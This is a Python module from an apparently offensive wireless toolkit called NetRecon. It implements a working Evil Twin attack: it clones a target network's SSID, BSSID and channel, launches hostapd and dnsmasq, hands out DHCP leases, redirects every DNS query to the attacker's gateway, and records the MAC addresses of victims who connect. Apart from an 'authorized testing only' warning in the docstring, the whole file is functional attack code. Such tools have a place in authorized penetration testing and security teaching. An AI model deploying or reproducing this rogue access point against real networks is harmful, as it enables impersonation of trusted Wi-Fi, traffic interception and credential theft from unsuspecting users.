"""
NetRecon — Evil Twin AP Engine
Orchestrates hostapd + dnsmasq to create a rogue Access Point
that mimics a legitimate network. Supports Open, WPA2-PSK modes,
client monitoring, and graceful cleanup.

⚠️  Authorized testing only. Illegal on unauthorized networks.
"""

from __future__ import annotations

import atexit
import os
import re
import subprocess
import threading
import time
from pathlib import Path
from typing import Callable, Optional

from netrecon.utils.console import console, print_info, print_success, print_warning

# Config file paths
_HOSTAPD_CONF  = Path("/tmp/netrecon_hostapd.conf")
_DNSMASQ_CONF  = Path("/tmp/netrecon_dnsmasq.conf")

# ── Config templates ──────────────────────────────────────────────────────────

HOSTAPD_BASE = """\
interface={interface}
driver=nl80211
ssid={ssid}
hw_mode=g
channel={channel}
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
wmm_enabled=0
{wpa_block}"""

WPA2_BLOCK = """\
wpa=2
wpa_passphrase={password}
wpa_key_mgmt=WPA-PSK
wpa_pairwise=TKIP
rsn_pairwise=CCMP"""

DNSMASQ_CONF_TPL = """\
interface={interface}
dhcp-range=192.168.100.10,192.168.100.200,255.255.255.0,12h
dhcp-option=3,192.168.100.1
dhcp-option=6,192.168.100.1
server=8.8.8.8
log-queries
address=/#/192.168.100.1"""


def generate_hostapd_config(
    interface: str,
    ssid:      str,
    channel:   int,
    security:  str = "open",
    password:  str = "",
    bssid:     Optional[str] = None,
) -> str:
    """Generate and write a hostapd.conf file.

    Args:
        interface: AP interface (e.g. ``"wlan1"``).
        ssid:      Network name to broadcast.
        channel:   WiFi channel (1-14).
        security:  ``"open"`` or ``"wpa2"``.
        password:  PSK for WPA2 (ignored for open).
        bssid:     Optional custom BSSID (MAC) for the AP.

    Returns:
        Path to the written config file.
    """
    wpa_block = WPA2_BLOCK.format(password=password) if security == "wpa2" else ""
    conf = HOSTAPD_BASE.format(
        interface=interface, ssid=ssid, channel=channel, wpa_block=wpa_block
    )
    if bssid:
        conf += f"\nbssid={bssid}"
    _HOSTAPD_CONF.write_text(conf.strip() + "\n")
    return str(_HOSTAPD_CONF)


def generate_dnsmasq_config(interface: str) -> str:
    """Generate and write a dnsmasq.conf for the rogue AP subnet.

    Args:
        interface: AP interface (e.g. ``"wlan1"``).

    Returns:
        Path to the written config file.
    """
    _DNSMASQ_CONF.write_text(DNSMASQ_CONF_TPL.format(interface=interface).strip() + "\n")
    return str(_DNSMASQ_CONF)


def _setup_ap_interface(interface: str) -> None:
    """Assign the gateway IP to the rogue AP interface."""
    subprocess.run(["ip", "link", "set", interface, "up"], capture_output=True)
    subprocess.run(["ip", "addr", "flush", "dev", interface], capture_output=True)
    subprocess.run(
        ["ip", "addr", "add", "192.168.100.1/24", "dev", interface],
        capture_output=True,
    )


class EvilTwinAP:
    """Rogue Access Point orchestrator — hostapd + dnsmasq.

    Usage::

        ap = EvilTwinAP(ssid="FreeWifi", channel=6, interface="wlan1")
        ap.start()
        # wait for clients...
        ap.stop()
    """

    def __init__(
        self,
        ssid:      str,
        channel:   int,
        interface: str,
        security:  str = "open",
        password:  str = "",
        bssid:     Optional[str] = None,
        on_client: Optional[Callable[[dict], None]] = None,
    ):
        """
        Args:
            ssid:       SSID to broadcast.
            channel:    WiFi channel (1-14).
            interface:  AP-capable wireless interface (e.g. ``"wlan1"``).
            security:   ``"open"`` or ``"wpa2"``.
            password:   WPA2 PSK.
            bssid:      Override BSSID (useful when cloning an AP).
            on_client:  Callback called with ``{"mac": ..., "ip": ...}`` on connection.
        """
        self.ssid      = ssid
        self.channel   = channel
        self.interface = interface
        self.security  = security
        self.password  = password
        self.bssid     = bssid
        self.on_client = on_client

        self._hostapd_proc:  Optional[subprocess.Popen] = None
        self._dnsmasq_proc:  Optional[subprocess.Popen] = None
        self._monitor_thread: Optional[threading.Thread] = None
        self._running = False
        self.clients: list[dict] = []      # [{mac, ip, time}]
        self.log_lines: list[str] = []     # raw hostapd stdout

        atexit.register(self.stop)

    # ── Lifecycle ─────────────────────────────────────────────────────────────

    def start(self) -> None:
        """Launch hostapd and dnsmasq in background processes."""
        _setup_ap_interface(self.interface)

        conf_path = generate_hostapd_config(
            self.interface, self.ssid, self.channel,
            self.security, self.password, self.bssid,
        )
        dns_path = generate_dnsmasq_config(self.interface)

        # Launch hostapd
        self._hostapd_proc = subprocess.Popen(
            ["hostapd", conf_path],
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            text=True, bufsize=1,
        )

        # Launch dnsmasq
        self._dnsmasq_proc = subprocess.Popen(
            ["dnsmasq", "-C", dns_path, "--no-daemon"],
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            text=True, bufsize=1,
        )

        self._running = True
        self._monitor_thread = threading.Thread(
            target=self._monitor_output, daemon=True, name="evil-twin-monitor"
        )
        self._monitor_thread.start()

    def stop(self) -> None:
        """Terminate hostapd and dnsmasq, tear down interface IP."""
        self._running = False
        for proc in (self._hostapd_proc, self._dnsmasq_proc):
            if proc and proc.poll() is None:
                proc.terminate()
                try:
                    proc.wait(timeout=3)
                except subprocess.TimeoutExpired:
                    proc.kill()
        # Remove interface IP
        subprocess.run(
            ["ip", "addr", "flush", "dev", self.interface],
            capture_output=True,
        )
        # Clean up temp files
        for f in (_HOSTAPD_CONF, _DNSMASQ_CONF):
            f.unlink(missing_ok=True)

    def is_running(self) -> bool:
        return (
            self._running
            and self._hostapd_proc is not None
            and self._hostapd_proc.poll() is None
        )

    def clone_target(self, bssid: str, ssid: str, channel: int) -> None:
        """Configure this AP to clone a target network.

        Args:
            bssid:   Target AP BSSID to copy.
            ssid:    Target SSID.
            channel: Target channel.
        """
        self.bssid   = bssid
        self.ssid    = ssid
        self.channel = channel

    # ── Internal output monitor ───────────────────────────────────────────────

    def _monitor_output(self) -> None:
        """Parse hostapd stdout for client association events."""
        if not self._hostapd_proc:
            return
        for line in self._hostapd_proc.stdout:
            line = line.strip()
            if line:
                self.log_lines.append(line)
                if len(self.log_lines) > 200:
                    self.log_lines.pop(0)
            # Detect: "AP-STA-CONNECTED aa:bb:cc:dd:ee:ff"
            m = re.match(r"AP-STA-CONNECTED\s+([\da-fA-F:]{17})", line)
            if m:
                client = {"mac": m.group(1).upper(), "time": time.strftime("%H:%M:%S"), "ip": "—"}
                self.clients.append(client)
                if self.on_client:
                    try:
                        self.on_client(client)
                    except Exception:
                        pass
            if not self._running:
                break
